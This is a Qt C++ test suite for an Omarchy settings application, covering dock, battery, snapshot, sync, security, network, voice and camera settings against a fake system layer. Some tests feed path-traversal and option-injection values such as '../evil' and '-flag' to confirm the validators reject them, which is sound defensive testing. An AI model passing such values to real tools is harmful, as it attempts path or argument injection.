        sys.answer("omarchy-dock visibility", "");
        sys.answer("omarchy-dock background", "");
        writeText(dir.path() + "/config/omarchy/shell.json", R"({"dock":{"autohide":true,"background":"none"}})");
        QCOMPARE(store.read("desktop.dockVisibility").toString(), QString("hidden"));
        QCOMPARE(store.read("desktop.dockBackground").toString(), QString("none"));
        writeText(dir.path() + "/config/omarchy/shell.json", R"({"dock":{"visibility":"always"}})");
        QCOMPARE(store.read("desktop.dockVisibility").toString(), QString("always"));
        QCOMPARE(store.read("desktop.dockBackground").toString(), QString("auto"));
        // Desktop & Dock Restore Defaults resets dock visibility and background.
        QCOMPARE(store.resetPane("desktop"), QString());
        QVERIFY(sys.calls.contains("omarchy-dock visibility first-app"));
        // Dock pinning/unpinning/ordering accepts spaces (e.g. "Game Vibes") and rejects unsafe ids.
        QCOMPARE(store.act("dock.pin", {"Game Vibes"}), QString());
        QVERIFY(sys.calls.contains("omarchy-dock pin Game Vibes"));
        QCOMPARE(store.act("dock.unpin", {"Game Vibes"}), QString());
        QVERIFY(sys.calls.contains("omarchy-dock unpin Game Vibes"));
        QCOMPARE(store.act("dock.order", {"folio", "Game Vibes"}), QString());
        QVERIFY(sys.calls.contains("omarchy-dock pinned folio Game Vibes"));
        QVERIFY(!store.act("dock.pin", {"../evil"}).isEmpty());
        QVERIFY(!store.act("dock.pin", {"-flag"}).isEmpty());
        QVERIFY(!store.act("dock.pin", {"a/b"}).isEmpty());
        // Original icon set can never be removed even if a folder of that name exists.
        QDir().mkpath(dir.path() + "/config/omarchy/icons/original");
        QVERIFY(!store.act("icons.remove", {"original"}).isEmpty());

        // Region formats, edition, AliDNS, keyboard top row, gameExtras.
        QCOMPARE(store.read("general.formats").toString(), QString("en-GB"));
        QCOMPARE(store.list("regionFormats").toList().size(), 2);
        QCOMPARE(store.write("general.formats", "default"), QString());
        QVERIFY(sys.calls.contains("omarchy-region-formats default"));
        QVERIFY(!store.write("general.formats", "bad/format").isEmpty());
        QCOMPARE(store.write("network.dns", "AliDNS"), QString());
        QVERIFY(sys.calls.contains("omarchy-dns AliDNS"));
        const QVariantMap sysInfo = store.list("system").toMap();
        QCOMPARE(sysInfo.value("region").toString(), QString("cn"));
        QVERIFY(sysInfo.value("iconExtras").toBool());
        QVERIFY(sysInfo.value("gameExtras").toBool());
        QCOMPARE(store.list("hardware").toMap().value("keyboardTopRow").toString(), QString("fnkeys"));

        // Launches: omarchy-launch-editor, firmware, browser restart, password, fingerprint panel.
        QCOMPARE(store.act("edit", {"hyprland"}), QString());
        QVERIFY(launched.last().startsWith("omarchy-launch-editor "));
        QCOMPARE(store.act("system.firmware", {}), QString());
        QVERIFY(sys.calls.contains("omarchy-system firmware"));
        QCOMPARE(store.act("restart.browser", {}), QString());
        QCOMPARE(launched.last(), QString("omarchy-restart-browser"));
        QCOMPARE(store.act("launch", {"password"}), QString());
        QVERIFY(launched.last().contains("omarchy-drive-password"));
        QVERIFY(launched.last().contains("--login"));
        QCOMPARE(store.act("launch", {"fingerprint"}), QString());
        QCOMPARE(launched.last(), QString("omarchy-setup-security-fingerprint"));
    }

    void omarchy46BatteryChargeLimitGesturesAndSnapshots() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("omarchy-battery-limit status", "on\n");
        sys.answer("omarchy-battery-limit status --shell",
                   "state\ton\nsupported\t1\nmode\tthreshold\nend\t80\nstart\t75\n");
        sys.answer("omarchy-boot-backend", "systemd-boot\n");
        sys.answer("omarchy-snapshot list",
                   "12\tSnapshot 12 (4.6.0 · 2026-12-04 23:00)\n11\tPlain snapshot\n");
        Store store(pathsIn(dir), sys.exec());

        // Charge limit read/write, mixed/unsupported states, battery list parsing & machine-specific guard.
        QVERIFY(Store::isMachineSpecific("power.chargeLimit"));
        QCOMPARE(store.read("power.chargeLimit").toString(), QString("on"));
        const QVariantMap bat = store.list("battery").toMap();
        QVERIFY(bat.value("limitSupported").toBool());
        QCOMPARE(bat.value("limitState").toString(), QString("on"));
        QCOMPARE(bat.value("limitMode").toString(), QString("threshold"));
        QCOMPARE(bat.value("limitEnd").toInt(), 80);
        QCOMPARE(bat.value("limitStart").toInt(), 75);
        sys.answer("omarchy-battery-limit status", "mixed\n");
        QCOMPARE(store.read("power.chargeLimit").toString(), QString("on"));
        sys.answer("omarchy-battery-limit status", "unsupported\n");
        QVERIFY(!store.read("power.chargeLimit").isValid());
        sys.answer("omarchy-battery-limit status --shell", "state\ton\nsupported\t1\nmode\tfirmware\n");
        const QVariantMap fwBat = store.list("battery").toMap();
        QVERIFY(fwBat.value("limitSupported").toBool());
        QCOMPARE(fwBat.value("limitMode").toString(), QString("firmware"));
        QVERIFY(!fwBat.contains("limitEnd"));
        QCOMPARE(store.write("power.chargeLimit", "once"), QString());
        QVERIFY(sys.calls.contains("omarchy-battery-limit once"));
        QVERIFY(!store.write("power.chargeLimit", "fifty").isEmpty());

        // Touchpad gestures toggle (on by default; off writes disableDefaults; reset restores).
        QCOMPARE(store.read("trackpad.gestures"), QVariant(true));
        QCOMPARE(store.write("trackpad.gestures", false), QString());
        QCOMPARE(store.read("trackpad.gestures"), QVariant(false));
        QVERIFY(store.managedState().value("gestures").toObject().value("disableDefaults").toBool());
        bool foundManaged = false;
        for (const QVariant &v : store.list("managed").toList())
            if (v.toMap().value("kind") == "gesture" && v.toMap().value("key") == "disableDefaults")
                foundManaged = true;
        QVERIFY(foundManaged);
        QCOMPARE(store.resetPane("pointer"), QString());
        QCOMPARE(store.read("trackpad.gestures"), QVariant(true));

        // systemd-boot snapshots list without pkexec, splitting Omarchy's title format cleanly.
        QCOMPARE(store.list("storage").toMap().value("bootBackend").toString(), QString("systemd-boot"));
        const QVariantMap snaps = store.list("snapshots").toMap();
        QVERIFY(snaps.value("ok").toBool());
        QVERIFY(snaps.value("systemdBoot").toBool());
        QCOMPARE(snaps.value("snapshots").toList().size(), 2);
        const QVariantMap s0 = snaps.value("snapshots").toList()[0].toMap();
        QCOMPARE(s0.value("number").toInt(), 12);
        QCOMPARE(s0.value("description").toString(), QString("Snapshot 12"));
        QCOMPARE(s0.value("date").toString(), QString("2026-12-04 23:00 · 4.6.0"));
        QVERIFY(s0.value("bootable").toBool());
        const QVariantMap s1 = snaps.value("snapshots").toList()[1].toMap();
        QCOMPARE(s1.value("description").toString(), QString("Plain snapshot"));
        QCOMPARE(s1.value("date").toString(), QString());
        QVERIFY(!sys.calls.join("|").contains("pkexec"));
    }

    void omarchy46SoftwareCatalogAndDefaultApps() {
        QTemporaryDir dir;
        FakeSystem sys;
        writeText(dir.path() + "/omarchy/default/omarchy/omarchy-menu.jsonc",
                  "{\n"
                  "  \"install.ai.desktop.claude\": {\"label\":\"Claude Desktop\",\"action\":\"c\",\"disabled\":\"omarchy-pkg-present claude-desktop\"},\n"
                  "  \"remove.ai.desktop.claude\": {\"label\":\"Claude Desktop\",\"action\":\"rc\",\"when\":\"omarchy-pkg-present claude-desktop\"},\n"
                  "  \"install.ai.cli.antigravity\": {\"label\":\"Antigravity\",\"action\":\"omarchy-install-ai-cli agy\",\"disabled\":\"omarchy-pkg-present antigravity-cli\"},\n"
                  "  \"remove.ai.cli.antigravity\": {\"label\":\"Antigravity\",\"action\":\"omarchy-remove-ai-cli agy\",\"when\":\"omarchy-pkg-present antigravity-cli\"},\n"
                  "  \"install.ai.cli.ollama\": {\"label\":\"Ollama\",\"action\":\"o\",\"disabled\":\"omarchy-pkg-present ollama\"},\n"
                  "  \"remove.ai.cli.ollama\": {\"label\":\"Ollama\",\"action\":\"ro\",\"when\":\"omarchy-pkg-present ollama\"},\n"
                  "  \"install.cli.github\": {\"label\":\"GitHub\",\"action\":\"g\",\"disabled\":\"omarchy-pkg-present github-cli\"},\n"
                  "  \"remove.cli.github\": {\"label\":\"GitHub\",\"action\":\"rg\",\"when\":\"omarchy-pkg-present github-cli\"},\n"
                  "  \"install.gaming.vibes\": {\"label\":\"Game Vibes\",\"action\":\"gv\"},\n"
                  "  \"remove.gaming.vibes\": {\"label\":\"Game Vibes Game\",\"action\":\"rgv\",\"when\":\"true\"},\n"
                  "  \"setup.default.dictation.hex\": {\"label\":\"Hex\",\"action\":\"omarchy-default-dictation hex\"},\n"
                  "  \"remove.dictation.hex\": {\"label\":\"Hex\",\"action\":\"rh\",\"when\":\"omarchy-pkg-present hex\"}\n"
                  "}\n");
        sys.answerPrefix("bash -c", "i:agent.agy\ni:gaming.vibes\nlocal\npi\nagy\n");
        for (const char *cmd : {"plain", "ladybird"}) {
            const QString p = dir.path() + "/bin/" + QString::fromUtf8(cmd);
            writeText(p, "#!/bin/sh\n");
            QFile::setPermissions(p, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        }
        const QByteArray oldPath = qgetenv("PATH");
        qputenv("PATH", (dir.path() + "/bin").toUtf8());
        Store store(pathsIn(dir), sys.exec());
        QHash<QString, QVariantMap> items;
        for (const QVariant &v : store.list("software").toList())
            items.insert(v.toMap().value("key").toString(), v.toMap());
        const QVariantMap defaults = store.list("defaultApps").toMap();
        qputenv("PATH", oldPath);

        QCOMPARE(QSet<QString>(items.keyBegin(), items.keyEnd()),
                 (QSet<QString>{"ai.claude", "ai.ollama", "agent.agy", "cli.github", "gaming.vibes", "dictation.hex"}));
        QCOMPARE(items["ai.claude"].value("label").toString(), QString("Claude Desktop"));
        QCOMPARE(items["agent.agy"].value("removeId").toString(), QString("remove.ai.cli.antigravity"));
        QVERIFY(!items["agent.agy"].value("dropRemove").toBool());
        QCOMPARE(items["cli.github"].value("category").toString(), QString("cli"));
        QVERIFY(items["gaming.vibes"].value("repeatable").toBool());
        QVERIFY(!items["dictation.hex"].value("repeatable").toBool());
        QCOMPARE(defaults.value("editor").toStringList(), QStringList{"plain"});
        QCOMPARE(defaults.value("browser").toStringList(), QStringList{"ladybird"});
        QCOMPARE(defaults.value("agent").toStringList(), (QStringList{"local", "pi", "agy"}));
    }

    void omarchy46SyncAndWatcherPaths() {
        QTemporaryDir dir;
        FakeSystem sys;
        Paths p = pathsIn(dir);
        p.data = dir.path() + "/data";
        writeText(p.config + "/omarchy/shell.json",
                  R"({"dock":{"pinned":["folio"],"position":"bottom","visibility":"hidden","background":"glassy"}})");
        QDir().mkpath(p.config + "/omarchy/icons/my-icons");
        sys.answer("git -C " + p.config + "/omarchy/icons/my-icons remote get-url origin",
                   "https://github.com/someone/my-icons.git\n");
        Store store(p, sys.exec());

        const QString snap = store.syncDir();
        QCOMPARE(store.writeSyncSnapshot(snap, {}, {}), QString());
        const QJsonObject dock = QJsonDocument::fromJson(readText(snap + "/desktop/shell.json").toUtf8()).object().value("dock").toObject();
        QCOMPARE(dock.value("visibility").toString(), QString("hidden"));
        QCOMPARE(dock.value("background").toString(), QString("glassy"));
        const QJsonArray icons = QJsonDocument::fromJson(readText(snap + "/icons.json").toUtf8()).array();
        QCOMPARE(icons.size(), 1);
        QCOMPARE(icons[0].toObject().value("slug").toString(), QString("my-icons"));
        // Remove locally so syncPlan schedules installing it.
        QDir(p.config + "/omarchy/icons/my-icons").removeRecursively();
        QCOMPARE(store.syncPlan().value("icons").toList().size(), 1);
        // Legacy 4.5 dock.autohide in a synced shell.json is ignored by shellSubset.
        writeText(p.config + "/omarchy/shell.json", R"({"dock":{"position":"bottom"}})");
        writeText(snap + "/desktop/shell.json", R"({"dock":{"position":"bottom","autohide":true}})");
        QVERIFY(!store.syncPlan().value("desktop").toStringList().contains("shell"));
        // Export excludes machine-specific power.chargeLimit and keeps new 4.6 settings.
        sys.answer("omarchy-icons-current", "Arcade\n");
        sys.answer("omarchy-region-formats", "en-DK\n");
        sys.answer("omarchy-battery-limit status", "on\n");
        const QString exportFile = dir.path() + "/export46.json";
        QCOMPARE(store.act("settings.export", {exportFile}), QString());
        const QJsonObject exported = QJsonDocument::fromJson(readText(exportFile).toUtf8()).object().value("settings").toObject();
        QVERIFY(!exported.contains("power.chargeLimit"));
        QCOMPARE(exported.value("appearance.icons").toString(), QString("Arcade"));
        QCOMPARE(exported.value("general.formats").toString(), QString("en-DK"));
        QCOMPARE(exported.value("trackpad.gestures").toBool(), true);

        // Turkish percentage strings never collide with Qt's %1 placeholder.
        {
            QTemporaryDir langDir;
            const QString langFile = langDir.path() + "/lang";
            writeText(langFile, "tr\n");
            Translator tr(langFile, QStringLiteral(SRCDIR) + "/../src/i18n");
            const QString s = tr.translate("PanePower", "Topping up to 100% this time; returns to %1% after unplugging").arg(80);
            QVERIFY2(s.contains("100%") && s.contains("80%") && !s.contains("8000"), qPrintable(s));
        }

        // StateWatcher rules for new 4.6 paths.
        const QList<WatchRule> rules = StateWatcher::rules(p);
        const QStringList all{"power.chargeLimit", "appearance.icons", "general.formats",
                              "desktop.dockVisibility", "desktop.dockBackground"};
        QStringList ids, lists;
        StateWatcher::resolve(rules, all, p.state + "/omarchy/battery/limit", ids, lists);
        QVERIFY(ids.contains("power.chargeLimit"));
        QVERIFY(lists.contains("battery"));
        ids.clear(); lists.clear();
        StateWatcher::resolve(rules, all, p.config + "/omarchy/icons/my-icons", ids, lists);
        QVERIFY(lists.contains("iconSets"));
        ids.clear(); lists.clear();
        StateWatcher::resolve(rules, all, p.state + "/omarchy/current/icons", ids, lists);
        QVERIFY(ids.contains("appearance.icons"));
        QVERIFY(lists.contains("iconSets"));
        ids.clear(); lists.clear();
        StateWatcher::resolve(rules, all, p.config + "/uwsm/env.d/formats", ids, lists);
        QVERIFY(ids.contains("general.formats"));
        ids.clear(); lists.clear();
        StateWatcher::resolve(rules, all, p.config + "/omarchy/shell.json", ids, lists);
        QVERIFY(ids.contains("desktop.dockVisibility"));
        QVERIFY(ids.contains("desktop.dockBackground"));
    }

    // ---- Omarchy 4.6.1+ / 4.7 unified security, Ethernet, Tailscale, Agents, Voice, Camera ----
    void securityUnifiedCommandsAndTpmSsh() {
        QTemporaryDir dir;
        FakeSystem sys;
        // Stub unified omarchy-security-* commands in m_paths.omarchy/bin to test 4.7/edge mode.
        for (const char *bin : {"omarchy-security-fingerprint", "omarchy-security-fido2", "omarchy-security-sshd",
                                "omarchy-security-sudoless-docker", "omarchy-security-passwordless-login",
                                "omarchy-security-passwordless-sudo", "omarchy-security-secure-boot",
                                "omarchy-security-password", "omarchy-security-ssh-agent",
                                "omarchy-security-ssh-publish", "omarchy-security-ssh-sync",
                                "omarchy-security-tpm", "omarchy-hw-tpm2", "omarchy-luks-tpm2",
                                "omarchy-authenticated-github",
                                "omarchy-launch-floating-terminal-with-presentation"}) {
            const QString p = dir.path() + "/omarchy/bin/" + QString::fromUtf8(bin);
            writeText(p, "#!/bin/sh\n");
            QFile::setPermissions(p, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        }
        sys.answer("omarchy-hw-tpm2", "");
        sys.answer("omarchy-luks-tpm2 --active", "");
        sys.answer("omarchy-security-ssh-agent --active", "");
        sys.answer("omarchy-authenticated-github", "");
        sys.answer("omarchy-security-ssh-sync --active", "");
        sys.answer("omarchy-security-passwordless-login --active", "");
        sys.answer("omarchy-security-passwordless-sudo --active", "");

        Store store(pathsIn(dir), sys.exec());
        QStringList launched;
        store.setLauncher([&](const QString &prog, const QStringList &args) {
            launched << (QStringList{QFileInfo(prog).fileName()} + args).join(' ');
            return true;
        });

        QCOMPARE(store.terminalCommand("sshdSetup"), QStringList{"omarchy-security-sshd"});
        QCOMPARE(store.terminalCommand("sshdRemove"), (QStringList{"omarchy-security-sshd", "--disable"}));
        QCOMPARE(store.terminalCommand("fingerprintRemove"), (QStringList{"omarchy-security-fingerprint", "--disable"}));
        QCOMPARE(store.terminalCommand("fido2Remove"), (QStringList{"omarchy-security-fido2", "--disable"}));
        QCOMPARE(store.terminalCommand("dockerSetup"), QStringList{"omarchy-security-sudoless-docker"});
        QCOMPARE(store.terminalCommand("dockerRemove"), (QStringList{"omarchy-security-sudoless-docker", "--disable"}));
        QCOMPARE(store.terminalCommand("sudoPasswordless"), QStringList{"omarchy-security-passwordless-sudo"});
        QCOMPARE(store.terminalCommand("sudoPasswordlessOff"), (QStringList{"omarchy-security-passwordless-sudo", "--disable"}));
        QCOMPARE(store.terminalCommand("passwordlessLogin"), QStringList{"omarchy-security-passwordless-login"});
        QCOMPARE(store.terminalCommand("passwordlessLoginOff"), (QStringList{"omarchy-security-passwordless-login", "--disable"}));
        QCOMPARE(store.terminalCommand("secureBoot"), (QStringList{"env", "OMARCHY_PRESENTATION=1", "omarchy-security-secure-boot"}));
        QCOMPARE(store.terminalCommand("sshAgentRemove"), (QStringList{"omarchy-security-ssh-agent", "--disable-gcr"}));
        QCOMPARE(store.terminalCommand("tpmSetup"), QStringList{"omarchy-security-tpm"});
        QCOMPARE(store.terminalCommand("sshPublish"), QStringList{"omarchy-security-ssh-publish"});
        QCOMPARE(store.terminalCommand("sshRevoke"), QStringList{"omarchy-security-ssh-revoke"});
        QCOMPARE(store.terminalCommand("sshSync"), QStringList{"omarchy-security-ssh-sync"});

        QCOMPARE(store.act("launch", {"fingerprint"}), QString());
        QCOMPARE(launched.last(), QString("omarchy-security-fingerprint"));
        QCOMPARE(store.act("launch", {"password"}), QString());
        QVERIFY(launched.last().contains("omarchy-security-password"));
        QCOMPARE(store.act("launch", {"fido2"}), QString());
        QVERIFY(launched.last().contains("omarchy-security-fido2"));

        const QVariantMap sec = store.list("security").toMap();
        QVERIFY(sec.value("tpmHardware").toBool());
        QVERIFY(sec.value("tpmAvailable").toBool());
        QVERIFY(sec.value("tpmEnabled").toBool());
        QVERIFY(sec.value("sshTpmAgent").toBool());
        QVERIFY(sec.value("sshPublishAvailable").toBool());
        QVERIFY(sec.value("githubAuth").toBool());
        QVERIFY(sec.value("sshSyncActive").toBool());
        QVERIFY(sec.value("passwordlessLogin").toBool());
        QVERIFY(sec.value("passwordlessSudo").toBool());
    }

    void ethernetTailscaleAndAudioStreamMoving() {
        QTemporaryDir dir;
        FakeSystem sys;
        const QString helper = dir.path() + "/omarchy/bin/omarchy-audio-output-set-default";
        writeText(helper, "#!/bin/sh\n");
        QFile::setPermissions(helper, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        sys.answer("omarchy-network-ethernet status --json",
                   R"({"interfaces":[{"device":"enp9s0","connected":true,"carrier":true,"speed_mbps":1000,"ip":"192.168.1.50","prefix":24,"gateway":"192.168.1.1","dns":["1.1.1.1"]}]})");
        sys.answer("omarchy-network-ethernet list --json",
                   R"([{"name":"Wired 1","uuid":"11111111-1111-1111-1111-111111111111","active":true}])");
        sys.answer("pactl -f json list sinks",
                   R"([{"name":"alsa_out","properties":{"object.id":"42"}}])");
        Store store(pathsIn(dir), sys.exec());

        const QVariantMap eth = store.list("ethernet").toMap();
        QCOMPARE(eth.value("interfaces").toList().size(), 1);
        QCOMPARE(eth.value("profiles").toList().size(), 1);
        QCOMPARE(store.act("ethernet.connect", {"enp9s0"}), QString());
        QVERIFY(sys.calls.contains("omarchy-network-ethernet connect enp9s0"));
        QCOMPARE(store.act("ethernet.disconnect", {"enp9s0"}), QString());
        QVERIFY(sys.calls.contains("omarchy-network-ethernet disconnect enp9s0"));
        QCOMPARE(store.act("ethernet.dhcp", {"enp9s0"}), QString());
        QVERIFY(sys.calls.contains("omarchy-network-ethernet dhcp enp9s0"));
        QCOMPARE(store.act("ethernet.static", {"192.168.1.50/24", "192.168.1.1", "1.1.1.1, 8.8.8.8", "enp9s0"}), QString());
        QVERIFY(sys.calls.contains("omarchy-network-ethernet static 192.168.1.50/24 --gateway 192.168.1.1 --dns 1.1.1.1,8.8.8.8 enp9s0"));
        QVERIFY(!store.act("ethernet.static", {"bad-ip", "192.168.1.1", "", "enp9s0"}).isEmpty());
        QVERIFY(!store.act("ethernet.static", {"192.168.1.50/24", "bad-gw", "", "enp9s0"}).isEmpty());
        QVERIFY(!store.act("ethernet.static", {"192.168.1.50/24", "192.168.1.1", "not-dns", "enp9s0"}).isEmpty());
        QVERIFY(!store.act("ethernet.forget", {"-flag"}).isEmpty());
        QCOMPARE(store.act("ethernet.forget", {"Wired 1"}), QString());
        QVERIFY(sys.calls.contains("omarchy-network-ethernet forget Wired 1"));

        QCOMPARE(store.act("tailscale.up", {false}), QString());
        QVERIFY(sys.calls.contains("tailscale up"));
        QCOMPARE(store.act("tailscale.down", {}), QString());
        QVERIFY(sys.calls.contains("tailscale down"));

        // Switching default audio output uses Omarchy's stream-moving helper when present.
        QCOMPARE(store.write("sound.output", "alsa_out"), QString());
        QVERIFY(sys.calls.contains("omarchy-audio-output-set-default 42 alsa_out"));
    }

    void agentsVoiceCameraAndAudioExtras() {
        QTemporaryDir dir;
        FakeSystem sys;
        for (const char *bin : {"omarchy-agent-account-list", "omarchy-agent-instructions", "omarchy-voice",
                                "omarchy-camera", "omarchy-camera-tuning", "omarchy-camera-privacy",
                                "omarchy-audio-tuning", "omarchy-audio-mv7plus", "omarchy-hw-webcam"}) {
            const QString p = dir.path() + "/omarchy/bin/" + QString::fromUtf8(bin);
            writeText(p, "#!/bin/sh\n");
            QFile::setPermissions(p, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner);
        }
        writeText(dir.path() + "/config/omarchy/voice.json",
                  R"({"voice":"man","effect":"ribbons","language":"en","confirm_destructive_actions":false})");
        sys.answer("omarchy-agent-account-list --json",
                   R"([{"provider":"claude","name":"Claude","active":"main","threshold":90,"accounts":[{"id":"main","label":"Main","signedIn":true,"active":true}]}])");
        sys.answer("omarchy-camera-tuning match", "xps-13\n");
        sys.answer("omarchy-camera-tuning status", "active\n");
        sys.answer("omarchy-camera-privacy status", "on\n");
        sys.answer("omarchy-camera status --json", R"({"brightness":0.15,"gamma":1.2,"contrast":1.0,"saturation":1.1,"warmth":0.0,"tint":0.0})");
        sys.answer("omarchy-audio-tuning match", "xps-13-speakers\n");
        sys.answer("omarchy-audio-tuning status", "active\n");
        sys.answer("omarchy-audio-mv7plus status --json",
                   R"({"mode":"manual","gain":24,"tone":10,"hpf":"75","denoiser":true,"popper":false,"limiter":true,"compressor":"medium"})");

        Store store(pathsIn(dir), sys.exec());

        // Agent accounts & validation.
        QCOMPARE(store.list("agentAccounts").toList().size(), 1);
        QCOMPARE(store.act("agent.accountUse", {"claude", "work"}), QString());
        QVERIFY(sys.calls.contains("omarchy-agent-account-use claude work"));
        QVERIFY(!store.act("agent.accountUse", {"unknown", "work"}).isEmpty());
        QCOMPARE(store.act("agent.accountThreshold", {"claude", 85}), QString());
        QVERIFY(sys.calls.contains("omarchy-agent-account-threshold claude 85"));
        QVERIFY(!store.act("agent.accountThreshold", {"claude", 10}).isEmpty());
        QCOMPARE(store.act("agent.accountRename", {"codex", "main", "Work"}), QString());
        QVERIFY(sys.calls.contains("omarchy-agent-account-rename codex main Work"));
        QCOMPARE(store.act("agent.instructionsLink", {}), QString());
        QVERIFY(sys.calls.contains("omarchy-agent-instructions"));

        // Omarchy Voice read/write & exportability.
        QCOMPARE(store.read("voice.voice").toString(), QString("man"));
        QCOMPARE(store.read("voice.effect").toString(), QString("ribbons"));
        QCOMPARE(store.read("voice.language").toString(), QString("en"));
        QCOMPARE(store.read("voice.confirmDestructive"), QVariant(false));
        QCOMPARE(store.write("voice.voice", "woman"), QString());
        QVERIFY(sys.calls.contains("omarchy-voice voice woman"));
        QCOMPARE(store.write("voice.effect", "halo"), QString());
        QVERIFY(sys.calls.contains("omarchy-voice effect halo"));
        QCOMPARE(store.write("voice.language", "auto"), QString());
        QVERIFY(sys.calls.contains("omarchy-voice language auto"));
        QCOMPARE(store.write("voice.confirmDestructive", true), QString());
        QVERIFY(sys.calls.contains("omarchy-voice confirm-destructive-actions on"));
        QVERIFY(!Store::isMachineSpecific("voice.voice"));

        // Camera & Audio tuning / Shure MV7+ controls + machine-specific guard.
        QVERIFY(Store::isMachineSpecific("camera.brightness"));
        QVERIFY(Store::isMachineSpecific("sound.speakerTuning"));
        QVERIFY(Store::isMachineSpecific("sound.mv7Gain"));
        QCOMPARE(store.read("camera.tuning"), QVariant(true));
        QCOMPARE(store.read("camera.brightness").toDouble(), 0.15);
        QCOMPARE(store.write("camera.brightness", -0.25), QString());
        QVERIFY(sys.calls.contains("omarchy-camera brightness -- -0.25"));
        QCOMPARE(store.act("camera.reset", {}), QString());
        QVERIFY(sys.calls.contains("omarchy-camera reset"));
        QCOMPARE(store.read("sound.speakerTuning"), QVariant(true));
        QCOMPARE(store.write("sound.speakerTuning", false), QString());
        QVERIFY(sys.calls.contains("omarchy-audio-tuning off"));
        QCOMPARE(store.read("sound.mv7Mode").toString(), QString("manual"));
        QCOMPARE(store.read("sound.mv7Gain").toInt(), 24);
        QCOMPARE(store.write("sound.mv7Tone", -20), QString());
        QVERIFY(sys.calls.contains("omarchy-audio-mv7plus tone -- -20"));
        QCOMPARE(store.write("sound.mv7Compressor", "heavy"), QString());
        QVERIFY(sys.calls.contains("omarchy-audio-mv7plus compressor heavy"));

        // StateWatcher covers voice.json and camera.conf.
        const Paths p = pathsIn(dir);
        const QList<WatchRule> rules = StateWatcher::rules(p);
        QStringList ids, lists;
        StateWatcher::resolve(rules, {"voice.voice", "voice.effect", "camera.brightness"},
                              p.config + "/omarchy/voice.json", ids, lists);
        QVERIFY(ids.contains("voice.voice"));
        QVERIFY(ids.contains("voice.effect"));
        QVERIFY(lists.contains("agentInfo"));
        ids.clear(); lists.clear();
        StateWatcher::resolve(rules, {"voice.voice", "camera.brightness"},
                              p.config + "/omarchy/camera.conf", ids, lists);
        QVERIFY(ids.contains("camera.brightness"));
        QVERIFY(lists.contains("camera"));
    }

    void barCustomDefaultsMonitorBrightnessAndPhase3() {
        QTemporaryDir dir;
        FakeSystem sys;
        sys.answer("omarchy-brightness-display --monitor DP-1", "65%\n");
        Store store(pathsIn(dir), sys.exec());

        const QVariantMap br = store.list("monitorBrightness:DP-1").toMap();
        QVERIFY(br.value("supported").toBool());
        QCOMPARE(br.value("value").toInt(), 65);
        QCOMPARE(store.act("display.monitorBrightness", {"DP-1", 80}), QString());
        QVERIFY(sys.calls.contains("omarchy-brightness-display --no-osd --monitor DP-1 80%"));
        QVERIFY(!store.act("display.monitorBrightness", {"../bad", 80}).isEmpty());

        QCOMPARE(store.act("bar.use", {"local.neon-bar"}), QString());
        QVERIFY(sys.calls.contains("omarchy-bar use local.neon-bar"));
        QCOMPARE(store.act("bar.resetBar", {}), QString());
        QVERIFY(sys.calls.contains("omarchy-bar reset"));
        QCOMPARE(store.act("bar.defaults", {}), QString());
        QVERIFY(sys.calls.contains("omarchy-bar defaults"));
        QCOMPARE(store.act("dock.defaults", {}), QString());
        QVERIFY(sys.calls.contains("omarchy-dock defaults"));
        QCOMPARE(store.act("theme.refresh", {}), QString());
        QVERIFY(sys.calls.contains("omarchy-theme-refresh"));
        QCOMPARE(store.act("system.tiny", {}), QString());
        QVERIFY(sys.calls.contains("omarchy-system-tiny on"));

        QCOMPARE(store.terminalCommand("miseUpdate"), QStringList{"omarchy-update-mise"});
        QCOMPARE(store.terminalCommand("orphanPkgs"), QStringList{"omarchy-update-orphan-pkgs"});
        QCOMPARE(store.terminalCommand("batteryUsage"), QStringList{"omarchy-battery-usage"});
        QCOMPARE(store.terminalCommand("refreshHerdr"), QStringList{"omarchy-refresh-herdr"});
        QCOMPARE(store.terminalCommand("refreshChromium"), QStringList{"omarchy-refresh-chromium"});
        QCOMPARE(store.terminalCommand("refreshPacman"), QStringList{"omarchy-refresh-pacman"});
        QCOMPARE(store.terminalCommand("refreshNvim"), QStringList{"omarchy-nvim-refresh"});
        QCOMPARE(store.terminalCommand("voxtypeConfig"), QStringList{"omarchy-voxtype-config"});
        QCOMPARE(store.terminalCommand("voxtypeModel"), QStringList{"omarchy-voxtype-model"});
    }
};

QTEST_MAIN(OmasettingsTests)
#include "omasettings_tests.moc"
